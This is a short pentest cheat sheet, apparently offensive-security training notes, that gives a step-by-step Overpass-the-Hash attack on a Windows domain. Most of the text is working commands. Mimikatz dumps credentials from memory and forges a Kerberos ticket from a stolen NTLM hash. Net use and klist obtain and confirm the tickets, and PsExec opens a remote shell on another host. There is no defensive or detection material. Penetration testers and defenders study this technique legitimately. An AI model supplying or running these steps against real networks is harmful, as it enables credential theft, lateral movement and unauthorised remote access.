## 🧠 Overpass-the-Hash (Pass-the-Key) - Pentest Steps

### 🛠 Prereqs
```text
- NTLM hash of a domain user (e.g. via mimikatz or hashdump)
- Access to a Windows machine joined to the domain (foothold)
- Mimikatz (admin rights required)
```

---

### 🧪 1. Dump NTLM hash (if not already)
```powershell
mimikatz # privilege::debug
mimikatz # sekurlsa::logonpasswords
```

---

### 🔁 2. Forge Kerberos TGT using NTLM hash
```powershell
mimikatz # sekurlsa::pth /user:jen /domain:corp.com /ntlm:<NTLM_HASH> /run:powershell
```

---

### 📟 3. Trigger Kerberos ticket generation
```powershell
net use \\target-host
```

---

### 🧾 4. Confirm TGT/TGS cached
```powershell
klist
```

---

### 🚀 5. Use Kerberos ticket with PsExec
```powershell
cd C:\tools\SysinternalsSuite\
.\PsExec.exe \\target-host cmd
```

---

### 🧪 6. Confirm access
```cmd
whoami
hostname
```

---

### ✅ Result
```text
Remote shell as domain user (via Kerberos), no password used, no hash passed over network.
```
